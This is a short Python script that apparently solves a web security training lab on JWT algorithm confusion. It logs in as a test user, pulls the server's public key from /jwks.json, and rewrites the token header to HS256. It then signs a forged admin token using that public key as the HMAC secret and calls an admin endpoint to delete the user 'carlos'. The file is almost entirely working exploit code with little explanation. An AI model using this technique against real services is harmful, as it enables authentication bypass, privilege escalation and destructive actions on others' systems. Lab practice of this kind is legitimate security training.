import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from common import become_admin_payload, get_session_token, lab_session, public_key_from_jwk, public_key_to_pem_bytes, sign_hs256
import requests
import urllib3

urllib3.disable_warnings()

lab = lab_session("JWT authentication bypass via algorithm confusion")
lab.login("wiener", "peter")

jwks = lab.get("/jwks.json").json()
public_key = public_key_from_jwk(jwks["keys"][0])

header, payload = become_admin_payload(get_session_token(lab))
header["alg"] = "HS256"
header.pop("jwk", None)
header.pop("jku", None)
forged = sign_hs256(header, payload, public_key_to_pem_bytes(public_key))

# Use explicit Cookie header — requests.Session.cookies.set() mangles JWTs
cookie_header = {"Cookie": f"session={forged}"}
lab.session.get(lab.url("/admin/delete?username=carlos"), headers=cookie_header)
lab.check_solved()
